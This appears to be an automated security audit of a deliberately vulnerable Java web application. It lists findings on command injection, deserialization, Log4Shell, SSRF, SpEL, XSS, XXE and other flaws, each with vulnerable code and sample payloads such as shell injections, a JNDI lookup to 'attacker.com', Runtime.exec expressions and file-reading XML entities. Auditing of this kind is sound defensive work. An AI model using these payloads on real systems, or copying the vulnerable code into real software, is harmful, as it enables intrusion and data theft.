
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Java RMI Configuration (Lack of Security Manager)
- **File**: `src/main/java/org/joychou/RMI/Server.java`:15
- **CWE**: CWE-502
- **Evidence**:
```java
    public static void main(String args[]) {

        try {
            Server obj = new Server();
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
            System.out.println("绑定1099端口成功");
        } catch (Exception e) {
            System.err.println("Server exception: " + e.toString());
            e.printStackTrace();
        }
    }
```
- **Explanation**: The application exposes a Java RMI registry and remote object on port 1099 without configuring a `SecurityManager`. In Java RMI, if no SecurityManager is installed, the JVM allows the deserialization of arbitrary objects sent by clients. An attacker can exploit this by sending a malicious serialized object (e.g., using known gadget chains from libraries like Commons Collections, or via `java.lang.Runtime` if accessible) to the RMI endpoint. This leads to Remote Code Execution (RCE) on the server. Even if the `Hello` interface methods are simple, the RMI transport layer itself is vulnerable to deserialization attacks if the registry or remote object accepts arbitrary method calls or if the attacker can interact with the registry directly.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via User-Controlled Input
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInject` method directly concatenates the user-supplied `filepath` parameter into a shell command string executed via `sh -c`. An attacker can inject arbitrary shell commands by providing a value like `/tmp; cat /etc/passwd` or using command substitution `$(whoami)`. This allows remote code execution (RCE) with the privileges of the application process.

### [CRITICAL] OS Command Injection via HTTP Host Header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInjectHost` method retrieves the `Host` header from the HTTP request and directly concatenates it into a `curl` command executed via `sh -c`. Since the `Host` header is fully controlled by the client, an attacker can inject arbitrary commands (e.g., `; cat /etc/passwd` or `$(id)`). This results in remote code execution.

### [HIGH] Potential OS Command Injection via Weak Input Filtering
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
        String filterFilePath = SecurityUtil.cmdFilter(filepath);
        if (null == filterFilePath) {
            return "Bad boy. I got u.";
        }
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInjectSec` method relies on `SecurityUtil.cmdFilter` to sanitize input before passing it to `sh -c`. Unless `cmdFilter` implements a strict allowlist (e.g., only alphanumeric characters and specific safe paths), blacklist-based filtering is notoriously bypassable (e.g., using backticks, `$()`, or encoding tricks). If the filter is incomplete, this endpoint remains vulnerable to command injection. Given the context of the other endpoints, this is a high-risk pattern.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration with Credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects the `Origin` header directly into the `Access-Control-Allow-Origin` response header and enables `Access-Control-Allow-Credentials`. This allows any malicious website to make cross-origin requests with the victim's cookies (session hijacking) and read the response data, leading to sensitive information disclosure or account takeover.

### [MEDIUM] CORS Misconfiguration with Wildcard Origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
        response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin` to `*`. While this does not allow credentials to be sent automatically by browsers, it allows any website to read the response data. If the endpoint returns sensitive information (as seen in the `info` variable containing PII), this leads to information disclosure.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization via Java Native Serialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The application deserializes data from a user-controlled cookie (`rememberMe`) using Java's native `ObjectInputStream` without any validation or filtering. An attacker can craft a malicious serialized object (e.g., using tools like `ysoserial` with Commons Collections gadgets) and send it in the cookie. When `readObject()` is called, the malicious code executes, leading to Remote Code Execution (RCE).

### [CRITICAL] Insecure Deserialization via Jackson `enableDefaultTyping`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `ObjectMapper` is configured with `enableDefaultTyping()`, which allows Jackson to deserialize arbitrary classes specified in the JSON payload. This is a known vulnerability vector for deserialization attacks. An attacker can provide a JSON payload containing a malicious class name (e.g., `org.jsecurity.realm.jndi.JndiRealmFactory` as hinted in the comments) to trigger JNDI injection or other gadget chain executions, resulting in Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Deserialization via Fastjson AutoType
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application uses `com.alibaba.fastjson.JSON.parseObject` to deserialize user-supplied input (`params`) from an HTTP POST request. Fastjson versions prior to 1.2.80 (and even some later versions if not configured securely) are vulnerable to deserialization attacks via the `@type` field (AutoType). An attacker can send a crafted JSON payload containing a malicious `@type` (e.g., `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` as shown in the `main` method example) to instantiate arbitrary classes and execute arbitrary code on the server. This leads to Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method directly concatenates the user-supplied `file.getOriginalFilename()` with the upload directory path without sanitizing or normalizing the filename. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/passwd` or `../webapps/ROOT/shell.jsp`) to write files outside the intended `/tmp/` directory. This can lead to arbitrary file write, potentially resulting in Remote Code Execution (RCE) if the attacker writes to a web-accessible directory or a system configuration file.

### [HIGH] Path Traversal in Picture Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Similar to the previous vulnerability, the `uploadPicture` method uses `multifile.getOriginalFilename()` directly in the file path construction. Although there are checks for file extension and MIME type, the filename itself is not sanitized for path traversal characters. An attacker can upload a file with a valid image extension (e.g., `../../shell.jsp.jpg`) and potentially bypass certain web server configurations or write to unintended locations if the server processes files based on extension or if the traversal allows writing to a directory where execution is permitted. Note that while the extension check restricts the final suffix, the path traversal in the directory portion remains exploitable.

### [MEDIUM] Insecure Temporary File Handling / Race Condition
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:178`
- **CWE**: CWE-367
- **Evidence**:
```java
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
// 随机生成一个同后缀名的文件
File convFile = new File(randomFilePath);
boolean ret = convFile.createNewFile();
```
- **Explanation**: The `convert` method generates a random filename using a UUID and creates a file in a shared directory (`/tmp/`). While UUIDs are generally unique, the use of a static variable `randomFilePath` and the lack of atomic file creation with exclusive permissions (e.g., `Files.createTempFile`) can lead to race conditions or symlink attacks if the directory is world-writable and not properly secured. More critically, the file is created with default permissions, which might be readable by other users on the system, potentially leaking uploaded content. Additionally, if the application crashes or fails before deletion, these files remain in `/tmp/`, potentially accumulating sensitive data.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT Signature Verification Bypass (Algorithm Confusion / None)
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```java
        String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The application retrieves a JWT from a user-controlled cookie (`USER_COOKIE`) and passes it directly to `JwtUtils.getNicknameByJavaJwt` to extract the user identity. In many Java JWT libraries (such as older versions of `io.jsonwebtoken` or custom implementations), if the library does not strictly enforce the expected signing algorithm (e.g., HS256) or fails to reject the `alg: none` header, an attacker can forge a JWT with an unsigned payload. By crafting a token with `{"alg":"none"}` and a payload containing a valid username, the attacker can bypass authentication and impersonate any user, leading to privilege escalation or unauthorized access to protected resources.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell (JNDI Injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The application passes user-controlled input (`token`) directly to the Log4j logger. If the application uses a vulnerable version of Log4j 2 (specifically versions < 2.15.0, or < 2.17.0 for full mitigation), the logger will interpret JNDI lookup strings (e.g., `${jndi:ldap://attacker.com/exploit}`) within the log message. This allows an attacker to trigger a JNDI lookup, potentially leading to Remote Code Execution (RCE) by loading malicious classes from a remote LDAP or RMI server.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The endpoint `/path_traversal/vul` accepts a user-supplied `filepath` parameter and passes it directly to `getImgBase64`, which uses it to construct a `File` object and read its contents. There is no validation or sanitization of the input path. An attacker can use directory traversal sequences (e.g., `../../etc/passwd`) to read arbitrary files from the server's filesystem, leading to sensitive information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Unsafe Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint directly passes user-controlled input from the HTTP request body to the QLExpress engine's `execute` method without any sanitization or sandboxing. QLExpress allows invoking Java methods and creating objects. As demonstrated in the code comments (lines 16-18), an attacker can craft a malicious expression to instantiate a `URLClassLoader`, load a remote class, and execute arbitrary code on the server, leading to full Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
Process p = run.exec(cmd);
```
- **Explanation**: The `CommandExec` method takes a user-supplied `cmd` parameter directly from the HTTP request and passes it to `Runtime.getRuntime().exec()`. This allows an attacker to execute arbitrary operating system commands on the server by providing malicious input in the `cmd` query parameter.

### [CRITICAL] Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The `processBuilder` method constructs a shell command using `/bin/sh -c` with the user-supplied `cmd` parameter. This allows an attacker to inject arbitrary shell commands and execute them on the underlying operating system.

### [CRITICAL] Remote Code Execution via Script Engine
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsEngine` method takes a `jsurl` parameter and uses it to construct a JavaScript `load()` command, which is then evaluated by the Nashorn script engine. An attacker can provide a URL pointing to a malicious JavaScript file that executes arbitrary Java code (e.g., via `java.lang.Runtime.getRuntime().exec()`), leading to remote code execution.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: The `yarm` method uses the default `Yaml` constructor, which enables unsafe deserialization of arbitrary Java objects. An attacker can craft a malicious YAML payload (as shown in the comments) that instantiates dangerous classes (like `javax.script.ScriptEngineManager` or `java.net.URLClassLoader`) to achieve remote code execution.

### [CRITICAL] Remote Code Execution via Groovy Shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `groovyshell` method evaluates user-supplied input (`content`) directly using `GroovyShell.evaluate()`. Groovy scripts have full access to the Java runtime environment, allowing an attacker to execute arbitrary system commands or Java code, resulting in remote code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
              // sqli vuln code
              Statement statement = con.createStatement();
              String sql = "select * from users where username = '" + username + "'";
              logger.info(sql);
              ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can inject arbitrary SQL commands (e.g., `' OR '1'='1` or `'; DROP TABLE users; --`) to bypass authentication, extract sensitive data (including passwords as seen in the result set), or modify/delete database contents.

### [CRITICAL] SQL Injection via String Concatenation in PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
              String sql = "select * from users where username = '" + username + "'";
              PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query string is constructed via string concatenation *before* being passed to `prepareStatement`. This defeats the purpose of prepared statements, as the injection occurs during the query construction phase. An attacker can inject SQL syntax into the `username` parameter, which becomes part of the static SQL string, leading to full SQL injection.

### [HIGH] SQL Injection via MyBatis Dynamic SQL (Order By)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
    @GetMapping("/mybatis/orderby/vuln03")
    public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
        return userMapper.findByUserNameVuln03(sort);
    }
```
- **Explanation**: The `sort` parameter is passed directly to the MyBatis mapper method `findByUserNameVuln03`. In MyBatis, `ORDER BY` clauses often require dynamic column names or directions, which cannot be parameterized using `#{}` (which treats input as a literal string). If the mapper XML uses `${sort}` (string substitution) instead of `#{sort}`, this endpoint is vulnerable to SQL injection. Attackers can inject SQL fragments (e.g., `id desc--` or `id; DROP TABLE users`) to manipulate the query logic or execute arbitrary SQL.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) in URLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The endpoint accepts a user-controlled `url` parameter and passes it directly to `HttpUtils.URLConnection` without any validation or sanitization. This allows an attacker to specify arbitrary protocols (such as `file://`, `gopher://`, `http://` to internal IPs) to read local files, access internal services, or perform port scanning. The Javadoc explicitly confirms this vulnerability with the example `file:///etc/passwd`.

### [CRITICAL] Server-Side Request Forgery (SSRF) in httpURLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Similar to the previous endpoint, this method takes a user-supplied `url` and uses it to make an HTTP request via `HttpUtils.HttpURLConnection` without security checks. An attacker can exploit this to access internal network resources or sensitive local files.

### [CRITICAL] Server-Side Request Forgery (SSRF) in openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
        // ...
    }
```
- **Explanation**: The `openStream` endpoint constructs a `java.net.URL` object from the user-controlled `url` parameter and opens a stream to it. There is no validation of the protocol or host. This allows attackers to read arbitrary local files (e.g., `file:///etc/passwd`) or interact with internal services. The response content is streamed back to the client, leading to direct data exfiltration.

### [CRITICAL] Server-Side Request Forgery (SSRF) in HttpSyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: This endpoint passes the user-controlled `url` directly to `HttpUtils.HttpAsyncClients` without any SSRF protection mechanisms (such as the `SecurityUtil.startSSRFHook()` used in other methods). This allows unauthenticated attackers to force the server to make requests to arbitrary destinations.

### [CRITICAL] Server-Side Request Forgery (SSRF) in RestTemplateUrlBanRedirects
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttpBanRedirects`. Although the name suggests redirects are banned, the initial request is still made to the user-controlled URL. If the underlying `RestTemplate` or `HttpService` implementation does not strictly validate the target host against a whitelist or block private IP ranges, this is vulnerable to SSRF.

### [CRITICAL] Server-Side Request Forgery (SSRF) in RestTemplateUrl
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: This endpoint passes the user-controlled `url` to `httpService.RequestHttp`. Without visible validation logic in the controller, and given the pattern of other "vuln" endpoints in this class, this is highly likely to be vulnerable to SSRF, allowing access to internal resources.

### [CRITICAL] Server-Side Request Forgery (SSRF) in hutoolHttp
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `cn.hutool.http.HttpUtil.get`. Hutool's `HttpUtil` does not perform SSRF protection by default. An attacker can use this endpoint to scan internal networks or access sensitive internal services.

### [HIGH] DNS Rebinding SSRF in DnsRebind
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: This endpoint attempts to mitigate SSRF using `SecurityUtil.checkSSRFWithoutRedirect`, but it explicitly disables DNS caching (`networkaddress.cache.negative.ttl = 0`). This configuration makes the application vulnerable to DNS Rebinding attacks. An attacker can register a domain that initially resolves to a safe public IP (passing the check) but then re-resolves to a private/internal IP (e.g., `127.0.0.1` or `169.254.169.254`) when the actual HTTP request is made by `HttpUtil.get`, bypassing the security check.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java`:37
- **CWE**: CWE-1336
- **Evidence**:
```java
        Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The application directly passes the user-controlled `template` parameter from the HTTP request to `Velocity.evaluate()`. Apache Velocity templates allow the execution of arbitrary Java code via reflection and standard Java classes (e.g., `java.lang.Runtime`). An attacker can craft a malicious template string (as demonstrated in the code comments) to execute arbitrary system commands on the server, leading to Remote Code Execution (RCE).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The application directly passes user-controlled input (`value`) to the Spring Expression Language (SpEL) parser and evaluates it using the default `StandardEvaluationContext` (implicitly used when no context is provided). This allows an attacker to inject arbitrary SpEL expressions. By using the `T()` operator to access Java classes, an attacker can instantiate `java.lang.Runtime` and execute arbitrary system commands, leading to Remote Code Execution (RCE). For example, a payload like `T(java.lang.Runtime).getRuntime().exec('calc')` would execute the calculator application on the server.

### [CRITICAL] SpEL Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Similar to the first vulnerability, this endpoint evaluates user-controlled input as a SpEL expression. Although it uses `TemplateParserContext` (which requires the expression to be wrapped in `#{...}`), it explicitly creates a `StandardEvaluationContext`. This context grants full access to the Java type system, allowing attackers to use the `T()` operator to access dangerous classes like `java.lang.Runtime` and execute arbitrary commands. An attacker can exploit this by sending a payload such as `#{T(java.lang.Runtime).getRuntime().exec('whoami')}`.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `redirect` method takes a user-supplied `url` parameter and directly concatenates it with the Spring MVC `redirect:` prefix. This allows an attacker to craft a URL that redirects the user to an arbitrary external site (e.g., a phishing page). Since there is no validation or whitelist check on the `url` parameter, this constitutes an Open Redirect vulnerability.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `setHeader` method retrieves the `url` parameter from the request and sets it directly as the `Location` header in the HTTP response with a 301 status code. This results in an Open Redirect, allowing attackers to redirect victims to malicious sites.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: The `sendRedirect` method uses `response.sendRedirect(url)` with a user-controlled `url` parameter. Without validation, this allows an attacker to redirect users to any external domain, facilitating phishing attacks or bypassing security controls that rely on same-origin policies.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method takes user input from the `xss` parameter and returns it directly in the HTTP response body without any sanitization or encoding. Since the response is likely rendered as HTML (or interpreted by the browser), an attacker can inject arbitrary JavaScript code (e.g., `<script>alert(1)</script>`) via the URL. This allows for session hijacking, phishing, or defacement when a victim clicks a crafted link.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method accepts user input and stores it directly into a cookie named `xss` without validation or encoding. While setting a cookie itself doesn't execute code, it persists the malicious payload. This becomes exploitable when the payload is retrieved and rendered in another context (see next vulnerability).

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie Retrieval
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `show` method retrieves the value of the `xss` cookie and returns it directly in the response body without sanitization. Combined with the `store` endpoint, this creates a Stored XSS vulnerability. An attacker can first send a victim to `/xss/stored/store?xss=<script>malicious_code</script>` to set the cookie, and then when the victim visits `/xss/stored/show`, the malicious script executes in their browser.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure Deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The application uses XStream to deserialize XML data provided by the user (`request`). Crucially, it explicitly disables all security restrictions by adding `AnyTypePermission.ANY`. This allows the deserializer to instantiate any Java class present on the classpath. An attacker can craft a malicious XML payload that instantiates dangerous classes (such as `java.lang.Runtime`, `javax.script.ScriptEngineManager`, or gadget chains from libraries like Commons Collections) to execute arbitrary commands on the server, leading to full Remote Code Execution.

## src/main/java/org/joychou/controller/XXE.java

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```java
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The application parses user-supplied XML input using `XMLReader` without disabling external entity resolution or DTD processing. An attacker can inject a malicious XML payload containing an external entity reference (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read arbitrary files from the server or perform Server-Side Request Forgery (SSRF).

### [CRITICAL] XML External Entity (XXE) Injection in SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: The `SAXBuilder` from JDOM2 is used to parse user input without setting security features to disable DTDs or external entities. This allows attackers to exploit XXE vulnerabilities to access local files or internal network resources.

### [CRITICAL] XML External Entity (XXE) Injection in SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: The `SAXReader` from dom4j is instantiated with default settings, which allow external entity resolution. Parsing untrusted XML with this configuration exposes the application to XXE attacks, leading to information disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: The `SAXParserFactory` is used to create a parser without disabling DTD processing or external entities. This default configuration is vulnerable to XXE, allowing an attacker to include external entities in the XML payload to read sensitive files or make internal requests.

### [CRITICAL] XML External Entity (XXE) Injection in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons Digester is used to parse XML input without configuring it to reject DTDs or external entities. This makes the endpoint vulnerable to XXE attacks, where an attacker can define external entities to exfiltrate data or scan internal networks.

